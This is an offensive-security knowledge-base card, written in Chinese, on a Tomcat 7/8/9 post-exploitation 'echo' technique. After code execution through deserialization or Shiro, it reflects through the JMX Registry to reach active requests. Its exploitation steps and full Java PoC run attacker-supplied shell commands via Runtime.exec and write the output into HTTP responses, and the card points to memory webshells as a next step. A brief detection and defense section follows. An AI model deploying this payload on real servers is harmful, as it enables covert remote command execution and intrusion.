---
id: web-java-component-tomcat-registry-globalrequestprocessor-active-request-echo
title: Tomcat 7/8/9 无 request 回显：经 modeler Registry(MBeanServer) 取 GlobalRequestProcessor 的 RequestGroupInfo 遍历活跃 Request
type: scenario
domain: web
path: web/java/component/tomcat
technique: tomcat-registry-globalrequestprocessor-active-request-echo
tags:
- java
- tomcat
- echo
- jmx
- registry
- mbean
- request
- response
- shiro
- deserialization
- memshell
- reflection
cve: []
affected_versions: Tomcat 7、8、9（原文标注该方法通用，含 Shiro 环境；未覆盖 Tomcat 10）
severity: medium
confidence: medium
status: verified
created: '2026-12-11'
updated: '2026-12-11'
verification:
  verified_by: V1067
  verified_at: '2026-12-11T14:57:45+08:00'
  notes: 已对照原文全文及47张图核对：Registry->JmxMBeanServer.mbsInterceptor->DefaultMBeanServerInterceptor.repository->query GlobalRequestProcessor->BaseModelMBean.resource RequestGroupInfo->processors->RequestInfo.req->getNote(1) 与原文图47-49及代码一致，Shiro 用 getHeader 与原文一致；affected_versions 按原文“适用于Tomcat7,8,9包括shiro”标注。与 web-java-component-tomcat8-echo-chain-requestgroupinfo-getnote-writer 为同 sink 不同入口(Registry/JMX vs ThreadGroup)，保留并列。
url: /docs/web/java/component/tomcat/web-java-component-tomcat-registry-globalrequestprocessor-active-request-echo/
draft: false
kb_aliases:
- Registry 取 Request 回显
- GlobalRequestProcessor 回显
- Tomcat JMX 回显
- mbsInterceptor 反射
- DefaultMBeanServerInterceptor 取 RequestInfo
- Shiro 场景 Tomcat 回显
- Tomcat 7 不出网回显
---

## 一句话结论

在 Tomcat 7/8/9 中已能执行任意 Java 代码、但拿不到当前请求对象的场景（反序列化、Shiro rememberMe 等），可以不经过 `StandardContext` 或 `ApplicationFilterChain`，直接从 Tomcat 自带的 modeler `Registry`（本地 `JmxMBeanServer`）反射进入内部 Repository，按 `*:type=GlobalRequestProcessor,name="http*"` 查出 `RequestGroupInfo` MBean，遍历其 `processors` 列表中的 `RequestInfo.req`，用 coyote `Request.getNote(1)` 换成 catalina `Request`，再 `request.getResponse().getWriter()` 写出命令结果，即可完成不出网回显；该链对 Tomcat 7/8/9 通用且在 Shiro 环境下仍可用。

## 原理

- **RequestInfo 被登记进 Tomcat 自己的 JMX 注册表**：`AbstractProtocol$ConnectionHandler.process()` 在连接处理时创建 `Http11Processor` 并调用 `register(processor)`；`register()` 里取出该处理器的 `RequestInfo`（`processor.getRequest().getRequestProcessor()`），调用 `rp.setGlobalProcessor(global)` 把它挂进 `ConnectionHandler.global`（`RequestGroupInfo`），随后执行 `Registry.getRegistry(null, null).registerComponent(rp, rpName, null)`，把 RequestInfo 以 `type=RequestProcessor` 的 ObjectName 注册进 modeler Registry 背后的 `JmxMBeanServer`。同时协议自身的 `global`（RequestGroupInfo）也以 `Catalina:type=GlobalRequestProcessor,name=http-nio-<port>` 形式注册为 MBean，其 `resource` 就是同一个 `RequestGroupInfo`。
- **因此存在两条互相印证的对象路径**：一条是 `ConnectionHandler.global.processors`，另一条是 JMX 注册表中的 `GlobalRequestProcessor` MBean；两者最终都指向同一批活跃连接的 `RequestInfo`。本手法走后者：`Registry.getRegistry(null, null)` → `Registry.server`（`JmxMBeanServer`）→ 反射 `mbsInterceptor`（`DefaultMBeanServerInterceptor`）→ 反射 `repository`（`Repository`）→ `repository.query(new ObjectName("*:type=GlobalRequestProcessor,name=\"http*\""), null)` → `NamedObject` → 反射 `object`（`BaseModelMBean`）→ 反射 `resource`（`RequestGroupInfo`）→ 反射 `processors`（`ArrayList<RequestInfo>`）→ 反射 `req`（`org.apache.coyote.Request`）→ `getNote(1)`（`ADAPTER_NOTES`）→ `org.apache.catalina.connector.Request`。
- **为什么能绕开 Shiro 限制**：`lastServicedRequest` 方案依赖 `ApplicationFilterChain.internalDoFilter()` 在过滤器链执行完之后、调用 servlet 之前把请求写入 ThreadLocal；Shiro 反序列化在 `ShiroFilter.doFilter()` 内部触发，此时当前请求尚未写入 ThreadLocal，所以该方案在 Shiro 下取不到请求。而 `RequestInfo` 在连接处理器创建时（进入过滤器链之前）就已被登记进 Registry，与过滤器链执行状态无关，所以 Shiro 场景仍能从 Registry 取到当前请求。
- **为什么适用于 Tomcat 7/8/9**：这条链只依赖 Tomcat 自身的 modeler/Registry 与 `AbstractProtocol$ConnectionHandler.register()` 逻辑，不依赖 `WebappClassLoaderBase.getResources()`（8.5.78+ 已废）也不依赖 `ApplicationDispatcher.WRAP_SAME_OBJECT`（Tomcat 10 判断条件改变）。Tomcat 7 与 8 的差异只在 ObjectName：7 为 `http-bio-<port>`、8 为 `http-nio-<port>`，用通配 `name="http*"` 即可同时匹配；端口和 connector 名随部署变化，需要按 query 结果遍历。
- **回显为什么成立**：请求处理期间 `RequestInfo.req` 指向当前连接正在处理的 coyote Request，`getNote(1)` 取到的是同一请求的 catalina Request，`getResponse()` 也就是当前 HTTP 响应；把命令输出写入其 Writer 即可让客户端直接看到。一个 JVM 内可能有多个 connector、多条活跃 RequestInfo，需要遍历并用命令参数/请求头判空来选中攻击者自己的请求，避免写到其他请求的响应里。

## 触发条件

- 目标为 Tomcat 7、8、9（原文标注通用），已能在 JVM 内执行任意 Java 代码（反序列化 gadget、表达式注入、TemplatesImpl 静态块等）。
- Tomcat 的 modeler Registry 已随连接器初始化（默认部署即满足，无需开启远程 JMX），`AbstractProtocol` 的 domain 非空（默认 `Catalina`）。
- 执行时存在活跃的 `RequestInfo`（攻击者当前请求正在处理即可；异步/线程切换场景需注意执行线程时机）。
- JDK 允许反射 `com.sun.jmx.mbeanserver.JmxMBeanServer.mbsInterceptor`、`DefaultMBeanServerInterceptor.repository`、`BaseModelMBean.resource` 等字段（JDK 8 常规可用；JDK 9+ 模块强封装下需额外绕过）。
- 目标环境可能已消费请求体（如 Shiro 过滤器），命令参数宜放 GET 参数或请求头（原文提示 Shiro 用 `getHeader`）。

## 利用步骤

1. 取得 Tomcat modeler Registry 与其 MBeanServer：`Registry.getRegistry(null, null).getMBeanServer()`。
2. 反射 `JmxMBeanServer.mbsInterceptor` 得 `DefaultMBeanServerInterceptor`，再反射其 `repository` 字段得 `Repository`。
3. `repository.query(new ObjectName("*:type=GlobalRequestProcessor,name=\"http*\""), null)` 得到 `Set<NamedObject>`；遍历每个 `NamedObject`，反射 `object` 得 `BaseModelMBean`，反射 `resource` 得 `RequestGroupInfo`。
4. 反射 `RequestGroupInfo.processors`（ArrayList），遍历每个 `RequestInfo`，反射 `req` 得 coyote Request，`getNote(1)` 转成 catalina Request。
5. 从 Request 读取命令参数（`getParameter`，Shiro 下改 `getHeader`）；非空才执行，`Runtime.exec` 后把输出写入 `request.getResponse().getWriter()` 并 flush。
6. 访问触发点（如存在反序列化入口则投递触发链）即可在 HTTP 响应中看到命令回显；与 Filter 内存马不同，本手法不注册任何组件，JVM 重启后无需清理。

## PoC

```java
String pass = "cmd";
MBeanServer server = org.apache.tomcat.util.modeler.Registry.getRegistry(null, null).getMBeanServer();
Field f = Class.forName("com.sun.jmx.mbeanserver.JmxMBeanServer").getDeclaredField("mbsInterceptor");
f.setAccessible(true);
Object interceptor = f.get(server);
f = Class.forName("com.sun.jmx.interceptor.DefaultMBeanServerInterceptor").getDeclaredField("repository");
f.setAccessible(true);
Repository repository = (Repository) f.get(interceptor);
Set<NamedObject> set = repository.query(
        new ObjectName("*:type=GlobalRequestProcessor,name=\"http*\""), null);
for (NamedObject no : set) {
    f = Class.forName("com.sun.jmx.mbeanserver.NamedObject").getDeclaredField("object");
    f.setAccessible(true);
    Object mbean = f.get(no);                                  // BaseModelMBean
    f = Class.forName("org.apache.tomcat.util.modeler.BaseModelMBean").getDeclaredField("resource");
    f.setAccessible(true);
    Object group = f.get(mbean);                               // RequestGroupInfo
    f = Class.forName("org.apache.coyote.RequestGroupInfo").getDeclaredField("processors");
    f.setAccessible(true);
    ArrayList<?> processors = (ArrayList<?>) f.get(group);
    f = Class.forName("org.apache.coyote.RequestInfo").getDeclaredField("req");
    f.setAccessible(true);
    for (Object info : processors) {
        org.apache.coyote.Request coyoteReq = (org.apache.coyote.Request) f.get(info);
        org.apache.catalina.connector.Request request =
                (org.apache.catalina.connector.Request) coyoteReq.getNote(1);
        String cmd = request.getParameter(pass);               // Shiro 场景改用 getHeader(pass)
        if (cmd == null) continue;
        String[] cmds = System.getProperty("os.name").toLowerCase().contains("win")
                ? new String[]{"cmd.exe", "/c", cmd} : new String[]{"sh", "-c", cmd};
        Scanner s = new Scanner(Runtime.getRuntime().exec(cmds).getInputStream()).useDelimiter("\\a");
        String out = s.hasNext() ? s.next() : "";
        java.io.Writer w = request.getResponse().getWriter();
        Field usingWriter = request.getResponse().getClass().getDeclaredField("usingWriter");
        usingWriter.setAccessible(true);
        usingWriter.set(request.getResponse(), Boolean.FALSE);
        w.write(out);
        w.flush();
    }
}
```

说明：原文代码即按上述对象链反射取值；`usingWriter` 反射置 FALSE 是原文回显写法的一部分（干预 Tomcat 对 Writer/OutputStream 使用状态的判断），字段行为随版本可能有差异，上线前需按目标版本验证。Tomcat 7 的 MBean 名形如 `http-bio-8888`，8/9 形如 `http-nio-8080`，故用 `http*` 通配并遍历。

## 变体与关联

- **同一 sinks 的其他入口**：从 `Thread.currentThread().getThreadGroup()` 遍历 Acceptor 线程 → `NioEndpoint` → `ConnectionHandler.global` → `processors` 也能取到同一批 RequestInfo，见 [[web-java-component-tomcat8-echo-chain-requestgroupinfo-getnote-writer]]；本卡不依赖线程结构，在拿不到 Acceptor 线程或需要 Shiro 兼容时作为替代入口。
- **StandardContext 入口**：`WebappClassLoaderBase`（Tomcat 8/9）或 `StandardContext → ApplicationContext.service → StandardService.findConnectors() → AbstractProtocol.getHandler()` 也能到 `ConnectionHandler.global`，见 [[web-java-framework-shiro-rememberme-header-size-reflect-raise-limit-memshell]]、[[web-java-component-tomcat-standardcontext-threadgroup-acceptor-all-version]]；这些路径在 Tomcat 7 + Shiro 组合下受限，Registry 链更直接。
- **lastServicedRequest 入口**：依赖过滤器链完成后写入的 ThreadLocal，Shiro 场景不可用，见 [[web-java-deserialization-templatesimpl-lastservicedrequest-filter-memshell]]。
- **横向通用回显**：不确定容器时可用深度反射对象图搜索，见 [[web-java-deserialization-allecho-depth-reflect-request-response-echo]]。
- **与内存马的关系**：拿到 catalina Request 后同样可 `request.getServletContext()` 反射取 `StandardContext` 再注册 Servlet/Filter/Listener 内存马；本文的 Servlet 内存马示例即复用该 Request → ApplicationContextFacade → StandardContext 路径。

## 检测与防御

- 检测：RASP/Agent 监控 `org.apache.tomcat.util.modeler.Registry.getRegistry` 的反射调用、`JmxMBeanServer.mbsInterceptor`/`DefaultMBeanServerInterceptor.repository` 字段访问、`repository.query` 查询 `GlobalRequestProcessor` 以及 `RequestInfo.req`/`getNote(1)` 反射链；这些调用在业务代码中几乎不会出现，是内存马/回显载荷的强特征。
- 其他信号：响应体出现与业务无关的命令输出；单次请求中对多个 RequestInfo 的 `getResponse().getWriter()` 写操作；JVM 内异常的 JMX MBean 查询。
- 防御：根源仍是阻断任意 Java 代码执行入口（反序列化类过滤、Shiro 密钥更换、表达式沙箱），本链只是代码执行后的回显/利用辅助，不能靠关闭远程 JMX 防御（攻击者直接访问进程内静态 Registry，不需要 JMX 远程端口）；升级 JDK 并启用模块强封装可提高反射门槛；部署 RASP 并对 `TemplatesImpl`、反射修改 JMX 内部字段等行为告警。
